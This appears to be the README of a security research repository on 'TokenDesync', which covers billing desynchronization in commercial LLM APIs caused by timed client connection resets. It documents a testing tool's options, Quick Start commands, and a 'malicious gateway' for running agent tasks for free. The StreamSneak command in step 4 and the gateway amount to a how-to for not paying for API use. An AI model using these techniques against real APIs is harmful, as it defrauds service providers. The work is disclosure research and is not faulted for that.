# TokenDesync: Demystifying and Exploiting Token Accounting Desynchronization in Commercial LLM APIs


## Attack Demo

> **Note:** If the videos below do not render, please view them directly in the [`demo/`](demo/) directory.

### Agent-level exploitation: Complete agentic tasks for free (OpenAI GPT-5.6 Terra)

<!-- Record: start the malicious gateway, run an OpenCode agent task through it, task completes successfully, show token consumption ≈ 0 -->

<video src="demo/OpenAI-free-use-agent-task.mp4" controls width="100%"></video>

### StreamSneak: Obtain LLM responses without paying ()

<!-- Record: send a streaming request with a sentinel string, receive the full answer, connection resets on sentinel, then show the billing dashboard with $0 charged -->

<video src="demo/streamsneak.mp4" controls width="100%"></video>

### CacheSquat: Warm prefix cache for discounted inference ()

<!-- Record: (1) send a request and abort during prefill — no charge; (2) send the same prompt again — prefix cache hit, billed at discounted cached-token price -->

<video src="demo/DeepSeek-cachesquat.mp4" controls width="100%"></video>



## Overview

Commercial LLM APIs adopt a pay-as-you-go pricing model, charging users based on the number of tokens consumed by each request. TokenDesync is a novel threat which can cause the number of tokens processed by inference diverges from the number of tokens recorded for billing, leading to both under-billing and over-billing risks. A simple client-side connection reset issued at carefully chosen points in the LLM request lifecycle is sufficient to trigger it. 

This repo contains two main components: (1) a **black-box testing tool** that supports customizable response modes and connection reset parameters for detecting TokenDesync across different inference stages, implementing the black-box detection methodology described in the paper; (2) a **malicious gateway** implementation (modified LiteLLM proxy) that can be combined with any vulnerable LLM API and an [OpenCode](https://github.com/anomalyco/opencode) agent client to complete agentic tasks for free.

## Project Structure

```
TokenDesync/
├── main.py                  # CLI entry point and request orchestrator
├── request.py               # Single-request driver with controlled connection reset logic
├── payload.py               # Request body builder (supports multiple API formats)
├── result.py                # Result dataclass, SSE parsing, text extraction, sentinel matcher
├── stats.py                 # Statistics aggregation and formatting
├── exp_config.yaml          # Gateway configuration (model routing & experiment settings)
├── litellm/                 # Vendored & modified LiteLLM proxy with stream-disconnect experiment
│   └── litellm/proxy/
│       └── stream_disconnect_experiment.py   # Core malicious gateway logic
├── logs/                    # Raw response log files (timestamped)
└── captures/                # Gateway capture dumps (4-stage per request)
```

## Black-box Testing Tool Usage

### API Configuration

| Argument | Default | Description |
|---|---|---|
| `--base-url` | `https://api.openai.com` | API base URL |
| `--path` | `/v1/responses` | Endpoint path |
| `--model` | `gpt-5` | Model identifier |
| `--api-key` | `$API_KEY` | API key |
| `--max-tokens` | `2048` | Max output tokens |
| `--total` | `1` | Total requests to send |
| `--concurrency` | `8` | In-flight request cap |
| `--rate` | `0.0` | Requests/sec launch rate (0 = unbounded burst) |

### Connection Reset Triggers

These arguments control when the client performs a controlled connection reset to test TokenDesync behavior at different inference stages.

| Argument | Default | Description |
|---|---|---|
| `--abort-after-ms` | `-1` | Reset N ms after response headers arrive. For decode-phase timing. `-1` = disabled |
| `--abort-after-body-ms` | `-1` | Reset N ms after request body fully uploaded. For prefill-phase testing (reset at `t/2`). `-1` = disabled |
| `--abort-after-chunks` | `-1` | Reset after receiving N stream chunks. For decode-phase testing at `k/4`, `k/2`, `3k/4`. `-1` = disabled |
| `--abort-on-content` | `""` | Reset the instant this sentinel substring appears in the decoded answer. For StreamSneak attack. `""` = disabled |

### Streaming & Output

| Argument | Default | Description |
|---|---|---|
| `--stream` / `--no-stream` | `--stream` | Enable/disable streaming mode |
| `--print-response` / `--no-print-response` | `--print-response` | Print assembled answer to console |
| `--log-dir` | `logs` | Directory for raw response logs (`""` = disabled) |
| `--response-max-bytes` | `-1` | Truncate printed response to N bytes (`-1` = no limit) |

### Payload Construction

| Argument | Default | Description |
|---|---|---|
| `--prompt` | `""` | Exact prompt text. For StreamSneak, craft a prompt with a sentinel string |
| `--with-text` / `--no-with-text` | `--with-text` | Include random text block in prompt (to extend prefill duration) |
| `--text-length` | `32` | Characters of random text (use 4096+ for prefill-phase testing) |


## Supported API Formats

The tool auto-detects response formats from the SSE stream:

| Format | Example Event |
|---|---|
| OpenAI Responses API | `{"type":"response.output_text.delta","delta":"..."}` |
| Anthropic Messages API | `{"type":"content_block_delta","delta":{"text":"..."}}` |
| Chat Completions API | `{"choices":[{"delta":{"content":"..."}}]}` |
| Gemini API | `{"candidates":[{"content":{"parts":[{"text":"..."}]}}]}` |




## Quick Start

```bash
# Install dependencies
pip install httpx

# Set your API key
export API_KEY="sk-..."

# Step 1: Profile -- send a complete request to measure TTFB and chunk count
python main.py --base-url https://api.example.com --path /v1/chat/completions \
    --model <model> --text-length 4096

# Step 2: Prefill-phase test -- abort at t/2 ms after body upload
python main.py --base-url https://api.example.com --path /v1/chat/completions \
    --model <model> --text-length 4096 --abort-after-body-ms <t/2>

# Step 3: Decode-phase test -- abort after k/2 chunks
python main.py --base-url https://api.example.com --path /v1/chat/completions \
    --model <model> --text-length 4096 --abort-after-chunks <k/2>

# Step 4: StreamSneak -- abort on sentinel string
python main.py --base-url https://api.example.com --path /v1/chat/completions \
    --model <model> --prompt "Write a quicksort algorithm, then output <sentinel>, and finally tell me a fairy tale." \
    --abort-on-content "<sentinel>"
```

Raw responses are saved to `logs/responses_YYYYMMDD_HHMMSS.log` by default.



## Malicious Gateway Usage

See [LITELLM_GATEWAY.md](LITELLM_GATEWAY.md) for build, configuration, and run instructions of the modified LiteLLM proxy that implements agent-level StreamSneak exploitation.


